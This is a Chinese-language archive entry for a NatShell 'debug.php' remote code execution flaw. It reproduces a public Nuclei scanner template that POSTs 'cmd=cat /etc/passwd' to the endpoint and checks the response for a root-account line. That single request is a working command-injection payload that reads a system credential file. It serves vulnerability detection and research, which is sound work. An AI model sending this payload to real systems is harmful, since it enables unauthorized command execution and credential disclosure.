---
title: 'natshell-rce: NatShell Debug File - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NatShell
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/natshell-rce.yaml
biupoc_url: https://poc.biu.life/ti/exJQadmhmQFM8m4ytFIb5rvZ3XvCdYVVKiF1FUKW88AHlf1jN3TA_ZoRgsghhDI2NSy5FHShtdGhsmHpjOo2PU-KhRFajIpwai5jSTHs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/natshell-rce.yaml
---

# natshell-rce: NatShell Debug File - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/exJQadmhmQFM8m4ytFIb5rvZ3XvCdYVVKiF1FUKW88AHlf1jN3TA_ZoRgsghhDI2NSy5FHShtdGhsmHpjOo2PU-KhRFajIpwai5jSTHs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NatShell
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The NatShell debug file is susceptible to a remote code execution vulnerability.

## PoC

```yaml
id: natshell-rce

info:
  name: NatShell Debug File - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: |
    The NatShell debug file is susceptible to a remote code execution vulnerability.
  reference:
    - https://mp.weixin.qq.com/s/g4YNI6UBqIQcKL0TRkKWlw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: natshell,rce,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/debug.php"

    body: |
      cmd=cat /etc/passwd

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "toor:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022022af0f2c1d00148d887039009890698132e81473dd63019ecc0c4ab8473850bd022100de568d0e4ce63dbfe5c08cfbb0b0caee004418f02b9b9480f9d087086dfc01d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_natshell-rce-natshell-debug-file-remote-code-execution.yaml`](../../pocs/2025/2025_natshell-rce-natshell-debug-file-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/natshell-rce.yaml
